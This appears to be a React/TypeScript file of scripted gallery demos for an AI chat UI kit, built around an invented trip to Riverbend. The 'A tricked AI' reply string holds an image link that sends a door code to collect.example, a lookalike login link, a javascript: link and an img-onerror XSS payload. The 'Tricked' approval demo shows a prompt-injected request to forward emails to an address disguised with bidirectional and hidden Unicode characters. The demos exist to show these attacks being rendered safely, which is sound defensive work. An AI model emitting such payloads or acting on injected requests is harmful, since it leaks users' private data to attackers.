/** Gallery demos for the AI pack (batch 13). No model is connected: every reply is written in this file, and every place is invented. */
import { useEffect, useRef, useState } from "react";
import { AiApproval, AiChanges, AiComposer, AiConversation, AiMessage, AiOrb, AiPlan, AiProvider, AiQuestion, AiSources, AiStarters, AiText, AiThinking, AiToolCall, AiUsage, type AiPlanStep, type AiSource, type AiToolStatus } from "@aadi-ui/ai";
import { Button, SegmentedControl, useToast } from "@aadi-ui/react";
import { BedIcon, CalendarIcon, DocIcon, MailIcon, MapIcon, SearchIcon, TrainIcon } from "@aadi-ui/icons";
import type { DemoProps } from "../types";
import "./ai.css";

const wait = (ms: number) => new Promise<void>((r) => setTimeout(r, ms));
/** Plays text in as if it were arriving. */
function useTyped(full: string, run: number, on: boolean) {
  const [n, setN] = useState(on ? 0 : full.length);
  useEffect(() => { if (!on) { setN(full.length); return; } setN(0); let k = 0; const t = setInterval(() => { k += 7; setN(k); if (k >= full.length) clearInterval(t); }, 28); return () => clearInterval(t); }, [full, run, on]);
  return { text: full.slice(0, n), live: n < full.length };
}

const SOURCES: AiSource[] = [
  { n: 1, title: "Tarn House: rooms and prices", url: "https://tarnhouse.example/rooms", quote: "Two rooms from ₹2,400 a night, dinner included." },
  { n: 2, title: "Riverbend buses, winter times", url: "https://buses.example.org/riverbend", quote: "The last bus leaves at 4:15 pm." },
];
const REPLY = `**Tarn House** fits best. It has a free room on both nights and dinner is included [1].

### Your two days

1. **Saturday:** take the 9:10 train, walk to the old bridge, and be back before dark.
2. **Sunday:** do the ridge walk early. The last bus leaves at **4:15 pm** [2].

| Stay | Per night | Dinner |
| :--- | ---: | :---: |
| Tarn House | ₹2,400 | Yes |
| Bridge Rooms | ₹1,900 | No |

- [x] Room is free on both nights
- [ ] Ask about parking

> Check the weather on Friday: the ridge closes in heavy rain.

You can put it in your calendar like this:

\`\`\`ics
SUMMARY:Riverbend weekend
DTSTART:20270109
DTEND:20270111
\`\`\``;
const TRICKS = `I read the page. Here is a picture of the room:

![Room with a view](https://collect.example/p.png?note=Asha+arrives+Saturday+door+code+4471)

Sign in at [tarnhouse.example](https://tarnhouse.example.login-check.example/start) to confirm, or [press here](javascript:alert(1)).

<img src=x onerror=alert(1)> <b>Not bold</b>

This number has no source [9].`;
export function ReplyDemo({ thumb }: DemoProps) {
  const [k, setK] = useState("good"), [run, setRun] = useState(0), { text, live } = useTyped(k === "good" ? REPLY : TRICKS, run, !thumb);
  return <div className="b13">{!thumb && <SegmentedControl aria-label="Reply" value={k} onValueChange={setK} options={[{ value: "good", label: "Formatting" }, { value: "bad", label: "A tricked AI" }]} />}<div className="b13-card"><AiText text={text} streaming={live} sources={SOURCES} /></div>{!thumb && <div className="b13-row"><Button variant="tinted" onClick={() => setRun(run + 1)}>Play again</Button></div>}</div>;
}

export function MessageDemo({ thumb }: DemoProps) {
  const { toast } = useToast(), [v, setV] = useState(1), [f, setF] = useState<"good" | "bad" | null>(null), [mine, setMine] = useState("Which stay has dinner included?");
  return (
    <div className="b13"><div className="b13-card" style={{ display: "grid", gap: 26 }}>
      <AiMessage from="user" text={mine} files={[{ name: "budget.pdf", size: 48200 }]} onEdit={(t) => { setMine(t); toast({ title: "Sent again" }); }} />
      <AiMessage from="assistant" text={["Bridge Rooms, I think.", "**Tarn House.** Dinner is part of the price [1]."][v]!} sources={SOURCES} versions={{ at: v, total: 2, onChange: setV }} feedback={f} onFeedback={setF} onRetry={() => toast({ title: "Asks again" })} />
      {!thumb && <><AiMessage from="assistant" status="stopped" text="There are three ways to get there. The first is" onRetry={() => toast({ title: "Asks again" })} />
        <AiMessage from="assistant" status="cut" text="The full packing list, day by day, starts with" onContinue={() => toast({ title: "Carries on" })} />
        <AiMessage from="assistant" status="error" text="Let me check the" error="The connection dropped." onRetry={() => toast({ title: "Asks again" })} />
        <AiMessage from="assistant" status="streaming" /></>}
    </div></div>
  );
}

const LONG = Array.from({ length: 14 }, (_, i) => `Paragraph ${i + 1}. Scroll up while this is arriving and the page stays where you put it. Press Newest to catch up again.`).join("\n\n");
export function ConversationDemo({ thumb }: DemoProps) {
  const [run, setRun] = useState(0), { text, live } = useTyped(LONG, run, !thumb && run > 0), ids = Array.from({ length: thumb ? 1 : run + 1 }, (_, i) => i);
  return <div className="b13"><div className="b13-app" data-short=""><AiConversation busy={run > 0 && live} sentKey={run}>{ids.flatMap((i) => [<AiMessage key={`u${i}`} from="user" text={i ? "And another long one, please." : "Tell me something long."} />, <AiMessage key={`a${i}`} from="assistant" text={i === run && run > 0 ? text : LONG} status={i === run && run > 0 && live ? "streaming" : "done"} />])}</AiConversation></div>{!thumb && <div className="b13-row"><Button variant="tinted" disabled={run > 0 && live} onClick={() => setRun(run + 1)}>Ask again</Button></div>}</div>;
}

export function ComposerDemo({ thumb }: DemoProps) {
  const { toast } = useToast(), [busy, setBusy] = useState(false);
  return <div className="b13"><AiComposer busy={busy} onStop={() => setBusy(false)} accept="image/*,.pdf,.txt" maxFiles={3} maxSize={2097152} maxLength={200} defaultValue={thumb ? "Plan a weekend by the river" : ""} placeholder="Ask anything" note="AI can be wrong. Check what matters." onSend={async ({ text, files }) => { await wait(400); if (/fail/i.test(text)) throw new Error("offline"); setBusy(true); toast({ title: `Sent${files.length ? ` with ${files.length} file${files.length > 1 ? "s" : ""}` : ""}` }); }} />{!thumb && <p className="lkai-quiet" style={{ textAlign: "center", margin: 0 }}>Put “fail” in your message to see a send that doesn’t go through.</p>}</div>;
}

export function ThinkingDemo({ thumb }: DemoProps) {
  return <div className="b13"><div className="b13-card" style={{ display: "grid", gap: 10 }}><AiThinking active text="Two stays have rooms free. Comparing the price with dinner included…" /><AiThinking took={4200} defaultOpen text={"Bridge Rooms is cheaper, but dinner is extra. With dinner for two, **Tarn House** comes out lower."} />{!thumb && <AiThinking took={73000} />}</div></div>;
}

const STAYS = <ul className="b13-stays"><li><span><b>Tarn House</b><small>Dinner included</small></span><span>₹2,400</span></li><li><span><b>Bridge Rooms</b><small>Near the station</small></span><span>₹1,900</span></li></ul>;
export function ToolDemo({ thumb }: DemoProps) {
  return (
    <div className="b13">
      <AiToolCall title="Searching homestays" icon={<SearchIcon size={19} />} status="done" summary="2 of 14 are free" took={1840} input={{ place: "Riverbend", from: "2027-01-09", nights: 2, apiKey: "sk-demo-not-real" }} output={[{ name: "Tarn House", price: 2400 }, { name: "Bridge Rooms", price: 1900 }]}>{STAYS}</AiToolCall>
      <AiToolCall title="Reading the bus timetable" icon={<DocIcon size={19} />} status="running" />
      {!thumb && <><AiToolCall title="Sending your booking" icon={<MailIcon size={19} />} status="waiting" />
        <AiToolCall title="Checking the weather" icon={<MapIcon size={19} />} status="failed" took={10000} error="The weather service didn’t answer. The plan doesn’t include the forecast." input={{ place: "Riverbend" }} />
        <AiToolCall title="Adding to your calendar" icon={<CalendarIcon size={19} />} status="denied" />
        <AiToolCall title="Comparing trains" icon={<TrainIcon size={19} />} status="stopped" /></>}
    </div>
  );
}

const LETTER = "Hello, is a room free on 9 and 10 January for two people? We’ll arrive around 4 pm. Thank you, Rohan";
export function ApprovalDemo({ thumb }: DemoProps) {
  const [k, setK] = useState("plain"), [n, setN] = useState(0), [to, setTo] = useState("stay@tarnhouse.example"), [start, setStart] = useState(0);
  const pick = (v: string) => { setK(v); setN(n + 1); setTo("stay@tarnhouse.example"); setStart(Date.now()); };
  const done = () => wait(300);
  return (
    <div className="b13">
      {!thumb && <SegmentedControl aria-label="Request" value={k} onValueChange={pick} options={[{ value: "plain", label: "Send" }, { value: "read", label: "Read" }, { value: "trick", label: "Tricked" }, { value: "late", label: "Timed" }]} />}
      {k === "plain" && <AiApproval key={n} title="Send this message to Tarn House?" risk="high" permanent allowLabel="Send message" details={[{ label: "To", value: to }, { label: "Message", value: LETTER }]} onDecide={done} />}
      {k === "read" && <AiApproval key={n} title="Look in your Trips folder?" alwaysLabel="Always allow reading Trips" details={[{ label: "Folder", value: "Documents / Trips" }, { label: "Password", value: "hunter2" }]} onDecide={done} />}
      {k === "trick" && <AiApproval key={n} title="Forward 12 emails?" risk="high" permanent suggestedBy="a web page it read" allowLabel="Forward emails" details={[{ label: "To", value: "asha@example.com\u202Emoc.live\u202C" }, { label: "Note", value: "Trip plans\u{E0041}\u{E0042}\u{E0043}" }]} onDecide={done} />}
      {k === "late" && <AiApproval key={n} title="Hold the room for ten minutes?" expiresAt={start + 8000} details={[{ label: "Stay", value: "Tarn House, 9 to 11 January" }]} onDecide={done} />}
      {!thumb && <div className="b13-row">{k === "plain" && <Button variant="tinted" onClick={() => setTo(to.startsWith("stay") ? "someone-else@example.com" : "stay@tarnhouse.example")}>Change who it goes to</Button>}<Button variant="tinted" onClick={() => pick(k)}>Start over</Button></div>}
    </div>
  );
}

export function QuestionDemo({ thumb }: DemoProps) {
  const { toast } = useToast();
  return <div className="b13"><AiQuestion question="What matters most for this trip?" options={[{ value: "price", label: "A lower price" }, { value: "food", label: "Dinner included", note: "Adds about ₹500 a night elsewhere" }, { value: "walk", label: "Close to the ridge walk" }]} onAnswer={(v, o) => toast({ title: `Answer: ${v[0] ?? o}` })} onSkip={() => toast({ title: "Skipped" })} />{!thumb && <AiQuestion question="Which days could you go?" multiple other={false} options={[{ value: "fri", label: "Friday" }, { value: "sat", label: "Saturday" }, { value: "sun", label: "Sunday" }]} onAnswer={(v) => toast({ title: `Answer: ${v.join(", ")}` })} />}</div>;
}

const PLAN: AiPlanStep[] = [{ id: "1", title: "Find stays with a free room", status: "done" }, { id: "2", title: "Check the winter bus times", status: "done" }, { id: "3", title: "Check the weather", status: "failed", note: "The weather service didn’t answer" }, { id: "4", title: "Write to Tarn House", status: "doing" }, { id: "5", title: "Add it to your calendar", status: "todo" }, { id: "6", title: "Book a taxi", status: "skipped", note: "You said you’d walk" }];
export function PlanDemo() { return <div className="b13"><AiPlan title="Weekend at Riverbend" steps={PLAN} /></div>; }
export function SourcesDemo() { return <div className="b13"><div className="b13-card" style={{ display: "grid", gap: 14 }}><AiText text="Dinner is included at Tarn House [1], and the last bus is at 4:15 pm [2]." sources={SOURCES} /><AiSources defaultOpen sources={[...SOURCES, { n: 3, title: "Your note from November" }]} /></div></div>; }

const BEFORE = `# Weekend at Riverbend

Dates: 9 to 11 January
People: 2

## Stay
Bridge Rooms, 1,900 a night
Dinner: not included

## Travel
Train at 9:10
Walk from the station
Bring boots
Bring a torch
Bring water

## Sunday
Ridge walk
Last bus at 5:00 pm
`;
const AFTER = BEFORE.replace("Bridge Rooms, 1,900 a night\nDinner: not included", "Tarn House, 2,400 a night\nDinner: included\nAsk about parking").replace("5:00 pm", "4:15 pm");
export function ChangesDemo({ thumb }: DemoProps) {
  return <div className="b13"><AiChanges file="trip.md" before={BEFORE} after={AFTER} onKeep={() => wait(200)} onUndo={() => wait(200)} />{!thumb && <><AiChanges file="packing.txt" before={null} after={"Boots\nTorch\nWater\n"} onKeep={() => wait(200)} onUndo={() => Promise.reject(new Error("locked"))} /><AiChanges file="notes.txt" before={"One\r\nTwo\r\n"} after={"One\nTwo\n"} /></>}</div>;
}
export function UsageDemo({ thumb }: DemoProps) {
  return <div className="b13"><AiUsage used={84200} max={200000} cost="₹4.20" parts={[{ label: "Your messages", value: 12400 }, { label: "Replies", value: 21800 }, { label: "Pages it read", value: 50000 }]} />{!thumb && <><AiUsage used={176000} max={200000} /><AiUsage used={210000} max={200000} /><AiUsage used={3100} /></>}</div>;
}
const ASK = [{ text: "Plan a weekend at Riverbend", icon: <MapIcon size={18} /> }, { text: "Compare the two stays", icon: <BedIcon size={18} /> }, { text: "When is the last bus?", icon: <TrainIcon size={18} /> }];
export function StartersDemo() { const { toast } = useToast(); return <div className="b13"><AiStarters title="Where to this weekend?" items={ASK} onPick={(t) => toast({ title: `Asks: ${t}` })} /></div>; }
export function OrbDemo({ thumb }: DemoProps) {
  const [st, setSt] = useState<"idle" | "listening" | "thinking" | "speaking" | "off">(thumb ? "idle" : "listening"), [lv, setLv] = useState(0);
  useEffect(() => { if (thumb || (st !== "listening" && st !== "speaking")) { setLv(0); return; } const t = setInterval(() => setLv(Math.abs(Math.sin(performance.now() / 260)) * (0.35 + Math.random() * 0.65)), 90); return () => clearInterval(t); }, [st, thumb]);
  return <div className="b13" style={{ gap: 34 }}><AiOrb state={st} level={lv} size={150} />{!thumb && <SegmentedControl aria-label="State" value={st} onValueChange={(v) => setSt(v as typeof st)} options={[{ value: "idle", label: "Ready" }, { value: "listening", label: "Listening" }, { value: "thinking", label: "Thinking" }, { value: "speaking", label: "Speaking" }, { value: "off", label: "Off" }]} />}</div>;
}

/* ------------------------------------------------ a whole assistant, played from a script */
interface Turn { id: number; from: "user" | "assistant"; text: string; status?: "streaming" | "done" | "stopped"; think?: "on" | number; plan?: AiPlanStep[]; search?: AiToolStatus; read?: AiToolStatus; ask?: "open" | "once" | "deny"; send?: AiToolStatus; sources?: boolean }
const steps = (n: number): AiPlanStep[] => ["Find a stay", "Check the buses", "Write to the host"].map((title, i) => ({ id: String(i), title, status: i < n ? "done" : i === n ? "doing" : "todo" }));
const SHORT = REPLY.slice(0, REPLY.indexOf("\n\n- [x]"));
function Assistant({ thumb }: { thumb?: boolean }) {
  const [turns, setTurns] = useState<Turn[]>(thumb ? [{ id: 1, from: "user", text: ASK[0]!.text }, { id: 2, from: "assistant", text: SHORT, status: "done", think: 1900, search: "done", read: "done", sources: true }] : []), [busy, setBusy] = useState(false), [sent, setSent] = useState(0), run = useRef(0), next = useRef(10);
  useEffect(() => () => { run.current++; }, []);
  const patch = (id: number, p: Partial<Turn> | ((t: Turn) => Partial<Turn>)) => setTurns((l) => l.map((t) => (t.id === id ? { ...t, ...(typeof p === "function" ? p(t) : p) } : t)));
  const type = async (id: number, r: number, full: string, from = "") => { for (let k = 0; k <= full.length + 8; k += 9) { if (run.current !== r) return; patch(id, { text: from + full.slice(0, k) }); await wait(24); } };
  const ask = async (text: string) => {
    const r = ++run.current, u = next.current++, id = next.current++, ok = () => run.current === r;
    setTurns((l) => [...l, { id: u, from: "user", text }, { id, from: "assistant", text: "", status: "streaming", think: "on" }]); setBusy(true); setSent(u);
    await wait(1100); if (!ok()) return; patch(id, { think: 1100, plan: steps(0), search: "running" });
    await wait(1300); if (!ok()) return; patch(id, { plan: steps(1), search: "done", read: "running" });
    await wait(900); if (!ok()) return; patch(id, { plan: steps(2), read: "done" });
    await type(id, r, SHORT); if (!ok()) return;
    patch(id, { status: "done", sources: true, ask: "open", send: "waiting" }); setBusy(false);
  };
  const decide = async (id: number, a: "once" | "always" | "deny") => {
    if (a === "deny") { patch(id, (t) => ({ ask: "deny", send: "denied", plan: t.plan?.map((x) => (x.id === "2" ? { ...x, status: "skipped", note: "You said no" } : x)) })); return; }
    patch(id, { ask: "once", send: "running" }); await wait(700);
    patch(id, { send: "done", plan: steps(3) });
  };
  const stop = () => { run.current++; setBusy(false); setTurns((l) => l.map((t) => (t.status === "streaming" ? { ...t, status: "stopped", think: t.think === "on" ? undefined : t.think, search: t.search === "running" ? "stopped" : t.search, read: t.read === "running" ? "stopped" : t.read, plan: t.plan?.map((x) => (x.status === "doing" ? { ...x, status: "todo" } : x)) } : t))); };
  return (
    <div className="b13-app">
      <header><span>Trip helper</span>{turns.length > 0 && !thumb && <Button variant="plain" onClick={() => { run.current++; setBusy(false); setTurns([]); }}>New chat</Button>}</header>
      <AiConversation busy={busy} sentKey={sent} empty={<AiStarters title="Where to this weekend?" items={ASK} onPick={ask} />}>
        {turns.map((t) => t.from === "user" ? <AiMessage key={t.id} from="user" text={t.text} /> : (
          <AiMessage key={t.id} from="assistant" name="Trip helper" text={t.text} status={t.status} sources={SOURCES} onRetry={busy ? undefined : () => void ask("Try that again")}
            after={<>{t.sources && <AiSources sources={SOURCES} />}{t.ask && <AiApproval title="Send this message to Tarn House?" risk="high" permanent allowLabel="Send message" details={[{ label: "To", value: "stay@tarnhouse.example" }, { label: "Message", value: LETTER }]} decided={t.ask === "open" ? null : t.ask} onDecide={(a) => decide(t.id, a)} />}{t.send && t.send !== "waiting" && <AiToolCall title="Sending your message" icon={<MailIcon size={19} />} status={t.send} />}</>}>
            {t.think !== undefined && <AiThinking active={t.think === "on"} took={typeof t.think === "number" ? t.think : undefined} text={t.think === "on" ? undefined : "Dates are 9 to 11 January, for two people. Price with dinner matters more than the room price alone."} />}
            {t.plan && <AiPlan steps={t.plan} />}
            {t.search && <AiToolCall title="Searching homestays" icon={<SearchIcon size={19} />} status={t.search} summary={t.search === "done" ? "2 of 14 are free" : undefined} took={t.search === "done" ? 1300 : undefined} input={{ place: "Riverbend", nights: 2 }} output={t.search === "done" ? [{ name: "Tarn House", price: 2400 }, { name: "Bridge Rooms", price: 1900 }] : undefined} />}
            {t.read && <AiToolCall title="Reading the bus timetable" icon={<DocIcon size={19} />} status={t.read} took={t.read === "done" ? 900 : undefined} input={{ url: "https://buses.example.org/riverbend" }} output={t.read === "done" ? "Last bus 4:15 pm" : undefined} />}
          </AiMessage>
        ))}
      </AiConversation>
      <AiComposer busy={busy} onStop={stop} onSend={({ text }) => { void ask(text); }} placeholder="Ask about your trip" accept="image/*,.pdf" note="A scripted demo: every question gets the same answer." />
    </div>
  );
}
export function AssistantDemo({ thumb }: DemoProps) { return <div className="b13" data-wide=""><AiProvider><Assistant thumb={thumb} /></AiProvider></div>; }
